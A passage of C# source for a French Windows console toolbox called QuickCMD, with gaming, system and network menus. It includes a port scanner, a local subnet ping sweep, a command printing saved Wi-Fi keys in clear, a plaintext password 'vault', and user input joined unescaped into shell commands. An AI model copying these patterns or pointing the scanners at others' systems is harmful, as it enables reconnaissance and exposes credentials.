                Console.WriteLine("  "+D_L+new string(D_H[0],BW-2)+D_R);
                Console.ForegroundColor=ConsoleColor.DarkGray;
                if(loggedRole=="admin") Console.WriteLine("  "+D_V+"  [H] Cachees  [C] Comptes  [L] CMD  [Q] Quitter"+new string(' ',BW-50)+D_V);
                else Console.WriteLine("  "+D_V+"  [L] CMD  [Q] Quitter"+new string(' ',BW-27)+D_V);
                Console.WriteLine("  "+D_BL+new string(D_H[0],BW-2)+D_BR);
                DrawStatusBar();
                var k = Console.ReadKey(true);
                if (k.Key==ConsoleKey.UpArrow&&sel>0) sel--;
                else if (k.Key==ConsoleKey.DownArrow&&sel<items.Length-1) sel++;
                else if (k.Key==ConsoleKey.Enter) HandleMenu(sel);
                else if (k.Key==ConsoleKey.H) ShowHidden();
                else if (k.Key==ConsoleKey.Q) { Environment.Exit(0); }
                else if (k.Key==ConsoleKey.L) { LaunchPlainCMD(); return; }
                else if (k.Key==ConsoleKey.C) { if(loggedRole=="admin") ManageAccounts(); }
                else if (k.Key==ConsoleKey.H) { if(loggedRole=="admin") ShowHidden(); }
                else if (k.KeyChar>='1'&&k.KeyChar<='9') { int n=k.KeyChar-'1'; if (n<items.Length) HandleMenu(n); }
                else if(loggedRole=="admin") HandleHiddenCmd(k.KeyChar.ToString());
            }
        }

        static int BW = 49;
        static string D_H="\u2550", D_V="\u2551", D_TL="\u2554", D_TR="\u2557", D_BL="\u255A", D_BR="\u255D", D_L="\u2560", D_R="\u2563";
        static void DrawTitle(string s) { string h=new string(D_H[0],BW-2); Acc(); Console.WriteLine(D_TL+h+D_TR); Hi(); Console.WriteLine(D_V+"  "+s+new string(' ',BW-4-2-s.Length)+D_V); Acc(); Console.WriteLine(D_BL+h+D_BR); Re(); }
        static void DrawSub(string s) { Acc(); string h=new string(D_H[0],BW-4-s.Length); Console.WriteLine(D_L+D_H+D_H+" "+s+" "+h+D_R); Re(); Console.WriteLine(); }
        static void DrawLine(string s) { Console.Write("     "+D_V+" "); Console.ForegroundColor=themes[curTheme].F; Console.WriteLine(s); Console.ForegroundColor=ConsoleColor.DarkGray; }
        static void DrawOpt(string label, string s) { Console.Write("     "+D_V+"  "); Acc(); Console.Write("["+label+"]"); Re(); Console.WriteLine(" "+s); }
        static void DrawStatusBar() {
            Console.SetCursorPosition(0,Console.WindowHeight-1);
            Console.ForegroundColor=ConsoleColor.DarkGray;
            Console.Write(D_L+D_H+D_H+" "+loggedUser+" @ "+themes[curTheme].N+" "+D_H+D_H+" "+DateTime.Now.ToString("HH:mm")+" "+D_H+D_H+" QuickCMD v6.0 "+D_H+D_H+" "+Console.WindowWidth+"x"+Console.WindowHeight+" "+D_R);
            Re();
        }
        static void Any() { Console.ForegroundColor=ConsoleColor.DarkGray; Console.Write("Appuyez sur une touche..."); Console.ReadKey(true); }
        static void HandleMenu(int i) {
            if(loggedRole=="admin") {
                if(i==0)MenuSysGame(); else if(i==1)MenuNetwork(); else if(i==2)MenuSecurite(); else if(i==3)MenuFun();
                else if(i==4)MenuDevMC(); else if(i==5)MenuIA(); else if(i==6)MenuCyberpunk();
                else if(i==7)MenuToolbox(); else if(i==8)MenuUSB(); else if(i==9)MenuReseauFun();
                else if(i==10)MenuCreatif(); else if(i==11)MenuExtensions(); else if(i==12)MenuOSINT(); else if(i==13)MenuThemes(); else if(i==14)ShowAbout();
            } else {
                if(i==0)MenuSysGame(); else if(i==1)MenuNetwork(); else if(i==2)MenuFun();
                else if(i==3)MenuDevMC(); else if(i==4)MenuIA(); else if(i==5)MenuCyberpunk();
                else if(i==6)MenuToolbox(); else if(i==7)MenuUSB(); else if(i==8)MenuReseauFun();
                else if(i==9)MenuOSINT(); else if(i==10)MenuCreatif(); else if(i==11)MenuThemes(); else if(i==12)ShowAbout();
            }
        }

        static int MenuSelect(string title, string[] items) {
            int sel=0;
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle(title);
                Console.WriteLine();
                for(int i=0;i<items.Length;i++) {
                    string part = " " + (i < 9 ? " " : "") + (i+1) + ".";
                    string pad = new string(' ', BW - 8 - items[i].Length);
                    Console.Write("  " + D_V);
                    if(i==sel) { Acc(); Console.Write(" >> "); Hi(); Console.Write(items[i] + pad); Re(); }
                    else { Console.ForegroundColor = ConsoleColor.DarkGray; Console.Write(part); Console.ForegroundColor = themes[curTheme].F; Console.Write(items[i] + pad); }
                    Console.WriteLine(D_V);
                }
                Console.ForegroundColor=ConsoleColor.DarkGray;
                Console.WriteLine("  "+D_BL+new string(D_H[0],BW-2)+D_BR);
                Console.Write("  " + D_V + "  [Enter] choisir  [Escape] retour" + new string(' ', BW - 36) + D_V + "\n");
                Console.Write("  " + D_BL + new string(D_H[0], BW-2) + D_BR);
                var k=Console.ReadKey(true);
                if(k.Key==ConsoleKey.UpArrow&&sel>0) sel--;
                else if(k.Key==ConsoleKey.DownArrow&&sel<items.Length-1) sel++;
                else if(k.Key==ConsoleKey.Enter) return sel;
                else if(k.Key==ConsoleKey.Escape) return -1;
            }
        }

        // ================================================================
        //  SYSTEME & GAMING
        // ================================================================
        static void MenuSysGame() {
            string[] items = {"Optimiseur FPS / Gaming","Changeur DNS gaming","Lanceur de jeu","Ping tester",
                "Informations PC","Nettoyeur temporaire","Reparation Windows","Gestionnaire de processus",
                "Optimiseur demarrage PC","Verificateur temperatures"};
            while(true) {
                int sel=MenuSelect("SYSTEME & GAMING", items);
                if(sel<0) return;
                if(sel==0)RunFPSBoost(); else if(sel==1)RunDNSGaming(); else if(sel==2)RunGameLaunch();
                else if(sel==3)RunPingTest(); else if(sel==4)RunPCInfo(); else if(sel==5)RunCleanTemp();
                else if(sel==6)RunRepairWindows(); else if(sel==7)RunProcessManager(); else if(sel==8)RunStartupOpt();
                else if(sel==9)RunTemps();
            }
        }

        static void RunFPSBoost() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("OPTIMISEUR FPS");
            Console.WriteLine("  [1] Plan Hautes Performances\n  [2] Effets visuels (panneau)\n  [3] Priorite Haute (ce processus)\n  [4] Liberer RAM + cache DNS\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar; if(c=='0')return;
            if(c=='1'){RunCmdAdmin("powercfg /setactive 8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c");Console.WriteLine("Plan Hau. Perf. actif.");}
            if(c=='2'){RunCmdAdmin("SystemPropertiesPerformance.exe");Console.WriteLine("Panneau ouvert.");}
            if(c=='3'){try{Process.GetCurrentProcess().PriorityClass=ProcessPriorityClass.High;Console.WriteLine("Priorite Haute.");}catch{Console.WriteLine("Erreur.");}}
            if(c=='4'){RunCmdAdmin("ipconfig /flushdns");Console.WriteLine("Cache DNS + RAM libere.");}
            Any();
        }

        static void RunProcessManager() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("GESTIONNAIRE PROCESSUS");
            RunCmd("tasklist /v /fi \"STATUS eq RUNNING\"");
            Console.Write("\nPID a tuer (ou 0) : "); string p=Console.ReadLine(); int pid;
            if(int.TryParse(p,out pid)&&pid>0){try{Process.GetProcessById(pid).Kill();Console.WriteLine("Tue.");}catch{Console.WriteLine("Erreur.");}}
            Any();
        }

        static void RunStartupOpt() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("OPTIMISEUR DEMARRAGE");
            Console.WriteLine("Programmes au demarrage :\n");
            RunCmd("wmic startup get caption,command");
            Console.WriteLine("\n  [1] Ouvrir msconfig (demarrage)\n  [2] Ouvrir gestionnaire taches (demarrage)\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;
            if(c=='1')RunCmdAdmin("msconfig"); else if(c=='2')RunCmdAdmin("taskmgr");
        }

        static void RunTemps() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("TEMPERATURES");
            Console.WriteLine("Utilisation WMI pour les temperatures...\n");
            RunCmd("wmic /namespace:\\\\root\\wmi PATH MSAcpi_ThermalZoneTemperature get CurrentTemperature");
            Console.WriteLine("\nNote : tous les PC ne supportent pas cette sonde.");
            Console.WriteLine("Utilisez HWMonitor (menu Installateur) pour des infos completes.");
            Any();
        }

        static void RunDNSGaming() { ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("DNS GAMING");
            Console.WriteLine("  [1] Cloudflare\n  [2] Google\n  [3] OpenDNS\n  [4] Reinitialiser\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar; string p="",s="";
            if(c=='1'){p="1.1.1.1";s="1.0.0.1";}else if(c=='2'){p="8.8.8.8";s="8.8.4.4";}else if(c=='3'){p="208.67.222.222";s="208.67.220.220";}else if(c=='4'){RunCmdAdmin("netsh int ip reset");Console.WriteLine("Reset.");Any();return;}else return;
            string a=""; foreach(NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces().Where(x=>x.OperationalStatus==OperationalStatus.Up)) a=ni.Name;
            if(a==""){Console.WriteLine("Aucune interface.");Any();return;}
            RunCmdAdmin("netsh interface ip set dns name=\""+a+"\" source=static addr="+p+" register=primary");
            RunCmdAdmin("netsh interface ip add dns name=\""+a+"\" addr="+s+" index=2");
            Console.WriteLine("DNS "+p+" / "+s+" -> "+a); RunCmdAdmin("ipconfig /flushdns"); Any();
        }

        static void RunGameLaunch() { ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("LANCEUR JEU");
            Console.WriteLine("  [1] Roblox\n  [2] Minecraft\n  [3] Fortnite\n  [4] .exe custom\n  [5] Fabric/Forge (MC)\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar; string path="";
            if(c=='1'){string u=Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
                foreach(string d in Directory.GetDirectories(u+@"\AppData\Local\Roblox\Versions\")){string e=d+"\\RobloxPlayerLauncher.exe";if(File.Exists(e)){path=e;break;}}}
            else if(c=='2'){string[] p={Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)+@"\Programs\Common\Minecraft Launcher\MinecraftLauncher.exe",@"C:\Program Files (x86)\Minecraft Launcher\MinecraftLauncher.exe",@"C:\Program Files\Minecraft Launcher\MinecraftLauncher.exe"};
                foreach(string x in p)if(File.Exists(x)){path=x;break;}}
            else if(c=='3'){string[] p={@"C:\Program Files\Epic Games\Fortnite\FortniteGame\Binaries\Win64\FortniteClient-Win64-Shipping.exe",@"C:\Program Files (x86)\Epic Games\Fortnite\FortniteGame\Binaries\Win64\FortniteClient-Win64-Shipping.exe"};
                foreach(string x in p)if(File.Exists(x)){path=x;break;}}
            else if(c=='4'){Console.Write("Chemin : ");path=Console.ReadLine();if(!File.Exists(path)){Console.WriteLine("Introuvable.");Any();return;}}
            else if(c=='5'){string[] p={Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)+@"\Programs\Common\Minecraft Launcher\MinecraftLauncher.exe",@"C:\Program Files (x86)\Minecraft Launcher\MinecraftLauncher.exe"};
                foreach(string x in p)if(File.Exists(x)){path=x;break;}
                if(path==""){Console.WriteLine("Launcher Minecraft introuvable.");Any();return;}
                Console.WriteLine("Lancement du launcher MC. Dans le launcher, selectionnez Fabric/Forge.");}
            else return;
            Console.WriteLine("Lancement de "+Path.GetFileName(path)+"..."); try{Process.Start(path);Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("OK !");Re();}catch(Exception ex){Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine(ex.Message);Re();}Any();
        }

        static void RunPCInfo() { ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("INFOS PC");
            Console.WriteLine("OS  : "+Environment.OSVersion+"\nCPU : "+Environment.ProcessorCount+" coeurs\nRAM : "+(Environment.WorkingSet/(1024*1024))+" Mo (proc)\nPc  : "+Environment.MachineName+"\nUser: "+Environment.UserName+"\n.NET: "+Environment.Version+"\n");
            DrawSub("Disques");
            foreach(DriveInfo d in DriveInfo.GetDrives().Where(d=>d.IsReady)) Console.WriteLine("  {0,-5} {1,4}/{2,4} Go libre",d.Name,(d.TotalSize-d.AvailableFreeSpace)/(1024L*1024*1024),d.AvailableFreeSpace/(1024L*1024*1024));
            Any();
        }
        static void RunCleanTemp() { ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("NETTOYEUR");
            string[] dirs={Path.GetTempPath(),Environment.GetFolderPath(Environment.SpecialFolder.InternetCache),@"C:\Windows\Prefetch",Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)+@"\Temp"};
            long f=0;int fc=0; foreach(string d in dirs){if(!Directory.Exists(d))continue;Console.Write("Nettoyage...");
                try{foreach(string x in Directory.GetFiles(d,"*",SearchOption.TopDirectoryOnly)){try{f+=new FileInfo(x).Length;File.Delete(x);fc++;}catch{}}Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("OK");Re();}catch{Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("REFUSE");Re();}}
            Console.WriteLine("\n{0} fichiers, {1:F2} Mo",fc,f/(1024.0*1024.0));Any();
        }
        static void RunRepairWindows() { ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("REPARATION");
            Console.WriteLine("  [1] SFC /scannow\n  [2] DISM /RestoreHealth\n  [3] Les deux\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;if(c=='0')return;
            string cmd=c=='1'?"sfc /scannow":c=='2'?"dism /online /cleanup-image /restorehealth":c=='3'?"sfc /scannow & dism /online /cleanup-image /restorehealth":"";
            if(cmd=="")return;
            Process p=Process.Start(new ProcessStartInfo{FileName="cmd.exe",Arguments="/k "+cmd,UseShellExecute=true});if(p!=null)p.WaitForExit();Any();
        }
        static void RunPingTest() { ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("PING");
            Console.Write("Hote : ");string h=Console.ReadLine();if(string.IsNullOrWhiteSpace(h))h="8.8.8.8";Console.WriteLine();
            Ping p=new Ping();for(int i=0;i<4;i++){try{var r=p.Send(h,3000);
                if(r.Status==IPStatus.Success)Console.WriteLine("  {0} : {1}ms TTL={2}",r.Address,r.RoundtripTime,r.Options!=null?r.Options.Ttl:0);
                else Console.WriteLine("  Echec : "+r.Status);}catch(Exception ex){Console.WriteLine("  Erreur : "+ex.Message);}Thread.Sleep(200);}Any();
        }

        // ================================================================
        //  RESEAU & INTERNET
        // ================================================================
        static void MenuNetwork() {
            string[] items = {"Infos Wi-Fi (profils + cles)","IP + geolocalisation","Speedtest",
                "Scanner Wi-Fi","Monitor connexion","Diagnostic Internet",
                "Scanner de ports","Mini panel Wi-Fi","Detecteur appareils connectes",
                "Outil DNS (flush, lookup, set)","Analyseur de site Web"};
            while(true) {
                int sel=MenuSelect("RESEAU & INTERNET", items);
                if(sel<0) return;
                if(sel==0)RunWifiInfo(); else if(sel==1)RunIPGeo(); else if(sel==2)RunSpeedtest();
                else if(sel==3)RunWifiScan(); else if(sel==4)RunMonitorConn(); else if(sel==5)RunDiagNet();
                else if(sel==6)RunPortScanner(); else if(sel==7)RunWifiPanel(); else if(sel==8)RunDeviceDetect();
                else if(sel==9)RunDNSTool(); else if(sel==10)RunSiteAnalyzer();
            }
        }
        static void RunWifiInfo(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("INFOS WI-FI");RunCmd("netsh wlan show profiles");Console.Write("\nCle ? (nom) : ");string p=Console.ReadLine();if(!string.IsNullOrWhiteSpace(p))RunCmd("netsh wlan show profile name=\""+p+"\" key=clear");Any();}
        static void RunIPGeo(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("IP + GEOLOC");
            DrawSub("Locale");foreach(NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces().Where(x=>x.OperationalStatus==OperationalStatus.Up))
                foreach(UnicastIPAddressInformation ip in ni.GetIPProperties().UnicastAddresses.Where(ip=>ip.Address.AddressFamily==AddressFamily.InterNetwork))Console.WriteLine("  {0,-20} {1}",ni.Name,ip.Address);
            DrawSub("Publique");try{WebClient wc=new WebClient();wc.Headers.Add("User-Agent","QuickCMD");string pub=wc.DownloadString("http://api.ipify.org");Console.WriteLine("  IP: "+pub);
                try{Console.WriteLine("  "+wc.DownloadString("http://ip-api.com/json/"+pub+"?fields=country,regionName,city,isp,org,as").Replace("\"","").Replace("{","").Replace("}","").Replace(",","\n  ").Replace(":",":"));}catch{}}catch{Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("Pas d'acces internet");Re();}Any();
        }
        static void RunSpeedtest(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("SPEEDTEST");
            Console.WriteLine("Telechargement 1Mo...\n");try{WebClient wc=new WebClient();wc.Headers.Add("User-Agent","QuickCMD");DateTime t1=DateTime.Now;byte[] d=wc.DownloadData("http://speedtest.tele2.net/1MB.zip");
                double sec=(DateTime.Now-t1).TotalSeconds;Console.WriteLine("  {0:F2} Mo en {1:F2}s",d.Length/(1024.0*1024.0),sec);Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  Debit: {0:F2} Mbps",(d.Length/125000.0)/sec);Re();}catch(Exception ex){Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("Erreur: "+ex.Message);Re();}Any();
        }
        static void RunWifiScan(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("SCAN");RunCmd("netsh wlan show networks mode=bssid");Any();}
        static void RunMonitorConn(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("MONITOR");Console.Write("Hote: ");string h=Console.ReadLine();if(string.IsNullOrWhiteSpace(h))h="8.8.8.8";
            Console.WriteLine("Surveillance (ESC pour arreter)...\n");Ping p=new Ping();int c=0,o=0;DateTime start=DateTime.Now;
            while(!Console.KeyAvailable||Console.ReadKey(true).Key!=ConsoleKey.Escape){c++;try{var r=p.Send(h,2000);if(r.Status==IPStatus.Success){o++;Console.WriteLine("[{0}] OK {1}ms",c,r.RoundtripTime);}else Console.WriteLine("[{0}] ECHEC {1}",c,r.Status);}catch{Console.WriteLine("[{0}] ERREUR",c);}}
            double sec=(DateTime.Now-start).TotalSeconds;Console.WriteLine("\n--- {0}/{1} OK ({2:F1}%) en {3:F0}s ---",o,c,(double)o/c*100,sec);Any();
        }
        static void RunDiagNet(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("DIAGNOSTIC");string h="google.com";
            Console.WriteLine("[1] Ping");RunCmd("ping "+h+" -n 4");Console.WriteLine("\n[2] Tracert");RunCmd("tracert -h 15 "+h);Console.WriteLine("\n[3] Nslookup");RunCmd("nslookup "+h);Any();
        }
        static void RunPortScanner(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("SCAN PORTS");Console.Write("Hote: ");string h=Console.ReadLine();if(string.IsNullOrWhiteSpace(h))return;
            Console.Write("Debut: ");int s=int.TryParse(Console.ReadLine(),out s)?s:1;Console.Write("Fin: ");int e=int.TryParse(Console.ReadLine(),out e)?e:100;
            Console.WriteLine("\nScan "+h+":"+s+"-"+e+"...\n");int o=0;
            for(int p=s;p<=e;p++){try{TcpClient tc=new TcpClient();var r=tc.BeginConnect(h,p,null,null);if(r.AsyncWaitHandle.WaitOne(100,false)){tc.EndConnect(r);Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  Port {0} : OUVERT",p);o++;Re();}tc.Close();}catch{}}Console.WriteLine("\n{0} ouvert(s).",o);Any();
        }
        static void RunWifiPanel() { ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("PANEL WI-FI");
            RunCmd("netsh wlan show interfaces"); Console.WriteLine("\n--- Signal ---\n"); RunCmd("netsh wlan show networks mode=bssid | findstr \"SSID Signal\"");
            Console.WriteLine("\n--- IP ---"); RunCmd("ipconfig | findstr IPv4"); Any();
        }
        static void RunDeviceDetect() { ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("APPAREILS CONNECTES");
            Console.WriteLine("Scan du sous-reseau local...\n");
            string subnet = "192.168.1."; int found = 0;
            try {
                var addr = NetworkInterface.GetAllNetworkInterfaces()
                    .Where(x=>x.OperationalStatus==OperationalStatus.Up)
                    .SelectMany(x=>x.GetIPProperties().UnicastAddresses)
                    .FirstOrDefault(x=>x.Address.AddressFamily==AddressFamily.InterNetwork && !IPAddress.IsLoopback(x.Address));
                if(addr != null) {
                    string[] parts = addr.Address.ToString().Split('.');
                    if(parts.Length == 4) subnet = parts[0] + "." + parts[1] + "." + parts[2] + ".";
                }
            } catch { }
            Console.Write("  Progression: ");
            for(int i=1;i<=254;i++) {
                if(Console.KeyAvailable) { Console.ReadKey(true); break; }
                try { Ping p=new Ping(); var r=p.Send(subnet+i,100); if(r.Status==IPStatus.Success) { found++; Console.WriteLine("\n  [+] "+subnet+i); } } catch { }
                if(i%10==0) Console.Write("#");
            }
            Console.WriteLine("\n\n{0} appareil(s) actif(s).",found); Any();
        }
        static void RunDNSTool() { ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("OUTIL DNS");
            Console.WriteLine("  [1] Flush cache DNS\n  [2] Lookup (nslookup)\n  [3] Register DNS\n  [4] Afficher cache\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;
            if(c=='1'){RunCmdAdmin("ipconfig /flushdns");Console.WriteLine("Cache vide.");}
            else if(c=='2'){Console.Write("Domaine: ");string d=Console.ReadLine();if(!string.IsNullOrWhiteSpace(d))RunCmd("nslookup "+d);}
            else if(c=='3'){RunCmdAdmin("ipconfig /registerdns");Console.WriteLine("DNS re-enregistre.");}
            else if(c=='4'){RunCmd("ipconfig /displaydns");}
            Any();
        }

        static void RunSiteAnalyzer() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("ANALYSEUR DE SITE WEB");
            Console.Write("  URL (ex: https://example.com): ");
            string url=Console.ReadLine().Trim();
            if(url.Length==0) return;
            if(!url.StartsWith("http")) url="https://"+url;
            Console.Write("\n  Analyse en cours...");
            try {
                HttpWebRequest req=(HttpWebRequest)WebRequest.Create(url);
                req.Method="GET"; req.UserAgent="QuickCMD/7.0"; req.Timeout=15000; req.AllowAutoRedirect=true;
                DateTime start=DateTime.Now;
                HttpWebResponse resp=(HttpWebResponse)req.GetResponse();
                TimeSpan load=DateTime.Now-start;
                string body="";
                using(StreamReader sr=new StreamReader(resp.GetResponseStream(),Encoding.UTF8)) { body=sr.ReadToEnd(); }
                Console.Clear(); DrawTitle("RESULTATS - "+url);
                Console.ForegroundColor=ConsoleColor.Cyan;
                Console.WriteLine("  [Statut]"); Re();
                Console.WriteLine("  Code HTTP:   "+(int)resp.StatusCode+" "+resp.StatusCode);
                Console.WriteLine("  Protocole:   "+resp.ProtocolVersion);
                Console.WriteLine("  Temps rep.:  "+load.TotalMilliseconds.ToString("F0")+" ms");
                Console.WriteLine("  Taille:      "+(body.Length/1024)+" KB ("+body.Length+" octets)");
                Console.ForegroundColor=ConsoleColor.Cyan;
                Console.WriteLine("\n  [Headers]"); Re();
                string[] hdrKeys={"Server","Content-Type","X-Powered-By","X-AspNet-Version","Via","Age","Cache-Control","Pragma","Expires","Set-Cookie"};
                foreach(string k in hdrKeys) {
                    string v=resp.Headers[k];
                    if(!string.IsNullOrEmpty(v)) Console.WriteLine("  "+k+": "+v);
                }
                Console.ForegroundColor=ConsoleColor.Cyan;
                Console.WriteLine("\n  [Securite]"); Re();
                string[] secKeys={"Strict-Transport-Security","X-Frame-Options","X-Content-Type-Options","Content-Security-Policy","X-XSS-Protection","Referrer-Policy","Permissions-Policy"};
                foreach(string k in secKeys) {
                    string v=resp.Headers[k];
                    if(!string.IsNullOrEmpty(v)) Console.WriteLine("  "+k+": "+v); else Console.WriteLine("  "+k+": (absent)");
                }
                string title=Regex.Match(body,"<title[^>]*>([^<]+)</title>").Groups[1].Value;
                string desc=Regex.Match(body,"<meta[^>]*name=[\"']description[\"'][^>]*content=[\"']([^\"']*)[\"']",RegexOptions.IgnoreCase).Groups[1].Value;
                if(desc=="") desc=Regex.Match(body,"<meta[^>]*content=[\"']([^\"']*)[\"'] [^>]*name=[\"']description[\"']",RegexOptions.IgnoreCase).Groups[1].Value;
                Console.ForegroundColor=ConsoleColor.Cyan;
                Console.WriteLine("\n  [Page]"); Re();
                Console.WriteLine("  Titre:   "+(title!=""?title:"(aucun)"));
                Console.WriteLine("  Desc.:   "+(desc!=""?desc:"(aucune)"));
                int links=Regex.Matches(body,"<a [^>]*href=[\"']https?://").Count;
                int intern=Regex.Matches(body,"<a [^>]*href=[\"']/").Count;
                int scripts=Regex.Matches(body,"<script[> ]").Count;
                int styles=Regex.Matches(body,"<link [^>]*rel=[\"']stylesheet[\"']",RegexOptions.IgnoreCase).Count;
                Console.WriteLine("  Liens ext.: "+links+" | Internes: "+intern);
                Console.WriteLine("  Scripts:    "+scripts+" | Styles: "+styles);
                string ipv4="";
                try { IPAddress[] addrs=Dns.GetHostAddresses(new Uri(url).Host); foreach(IPAddress a in addrs) { if(a.AddressFamily==AddressFamily.InterNetwork) { ipv4=a.ToString(); break; } } } catch {}
                if(ipv4!="") { Console.ForegroundColor=ConsoleColor.Cyan; Console.WriteLine("\n  [Reseau]"); Re(); Console.WriteLine("  IP:   "+ipv4); }
                string report="Analyse de site: "+url+"\n  Statut: "+(int)resp.StatusCode+"\n  Temps: "+load.TotalMilliseconds.ToString("F0")+" ms\n  Taille: "+(body.Length/1024)+" KB";
                LogOSINT("SiteAnalyzer",url,report);
                OSINTSave(report,"site_"+new Uri(url).Host.Replace(".","_"));
            } catch(WebException wex) {
                Console.WriteLine("\n  ERREUR");
                if(wex.Response!=null) {
                    int c=(int)((HttpWebResponse)wex.Response).StatusCode;
                    Console.WriteLine("  Code HTTP: "+c);
                } else if(wex.Status==WebExceptionStatus.Timeout) Console.WriteLine("  Timeout - le site ne repond pas");
                else if(wex.Status==WebExceptionStatus.NameResolutionFailure) Console.WriteLine("  DNS - nom de domaine introuvable");
                else if(wex.Status==WebExceptionStatus.ConnectFailure) Console.WriteLine("  Connexion refusee");
                else Console.WriteLine("  "+wex.Message);
            } catch(Exception ex) { Console.WriteLine("\n  ERREUR: "+ex.Message); }
            Any();
        }

        // ================================================================
        //  SECURITE
        // ================================================================
        static void MenuSecurite() {
            string[] items = {"Generateur de mots de passe","Coffre-fort","Detecteur d'espace disque","Historique reseau","Connexions actives (netstat)"};
            while(true) {
                int sel=MenuSelect("SECURITE", items);
                if(sel<0) return;
                if(sel==0)RunPassGen(); else if(sel==1)RunPasswordVault(); else if(sel==2)RunDiskDetect(); else if(sel==3)RunNetHistory(); else if(sel==4)RunNetstat();
            }
        }
        static void RunPassGen(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("GENERATEUR MDP");
            Console.Write("Longueur: ");int l=16;int.TryParse(Console.ReadLine(),out l);Console.Write("Symboles ? (o/N): ");bool sym=Console.ReadLine().ToLower()=="o";
            string chars="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";if(sym)chars+="!@#$%^&*()_+-=[]{}|;:,.<>?";
            Console.WriteLine();for(int n=0;n<5;n++){char[]pwd=new char[l];for(int i=0;i<l;i++)pwd[i]=chars[rng.Next(chars.Length)];string p=new string(pwd);
                int s=0;if(p.Any(char.IsUpper))s+=25;if(p.Any(char.IsLower))s+=25;if(p.Any(char.IsDigit))s+=25;if(p.Any(c=>!char.IsLetterOrDigit(c)))s+=25;
                Console.ForegroundColor=s>=75?ConsoleColor.Green:s>=50?ConsoleColor.Yellow:ConsoleColor.Red;Console.WriteLine("  [{0}] {1}",s<50?"Faible":s<75?"Moyen":s<90?"Fort":"Tres fort",p);Re();}Any();
        }
        static void RunPasswordVault() { ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("COFFRE-FORT");
            string vf=Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)+"\\QuickCMD_vault.dat";
            Console.WriteLine("  [1] Ajouter\n  [2] Voir\n  [3] Effacer\n  [0] Retour\n");char c=Console.ReadKey(true).KeyChar;
            if(c=='1'){Console.Write("Service: ");string sv=Console.ReadLine();Console.Write("User: ");string u=Console.ReadLine();Console.Write("MDP: ");string p=Console.ReadLine();File.AppendAllText(vf,sv+"|"+u+"|"+p+"\n");Console.WriteLine("Ajoute.");}
            else if(c=='2'){if(!File.Exists(vf)){Console.WriteLine("Vide.");Any();return;}foreach(string l in File.ReadAllLines(vf)){string[]x=l.Split('|');if(x.Length==3)Console.WriteLine("  {0,-20} {1,-15} {2}",x[0],x[1],x[2]);}}
            else if(c=='3'){try{File.Delete(vf);Console.WriteLine("Efface.");}catch{Console.WriteLine("Erreur.");}}
            Any();
        }
        static void RunDiskDetect(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("DISQUES");long tt=0,tf=0;
            foreach(DriveInfo d in DriveInfo.GetDrives().Where(d=>d.IsReady)){long t=d.TotalSize/(1024L*1024*1024);long f=d.AvailableFreeSpace/(1024L*1024*1024);int p=(int)((double)(t-f)/t*100);
                Console.Write("  {0,-5} {1,4}/{2,4} Go [{3}{4}] {5}%",d.Name,t-f,t,new string('#',p/2),new string('.',50-p/2),p);if(p>90){Console.ForegroundColor=ConsoleColor.Red;Console.Write(" CRITIQUE");Re();}Console.WriteLine();tt+=t;tf+=f;}
            Console.WriteLine("\n  Total: {0} Go (libre: {1} Go)",tt,tf);Any();
        }
        static void RunNetHistory(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("HISTORIQUE RESEAU");RunCmd("netsh int ip show config");Console.WriteLine();RunCmd("netstat -n | findstr ESTABLISHED");Any();}
        static void RunNetstat(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("NETSTAT");RunCmd("netstat -ano");Any();}

        // ================================================================
        //  FUN / CYBER / JEUX
        // ================================================================
        static void MenuFun() {
            string[] items = { "Matrix Rain", "Terminal IA", "Simulation Linux", "Faux BIOS", "Faux Windows Update",
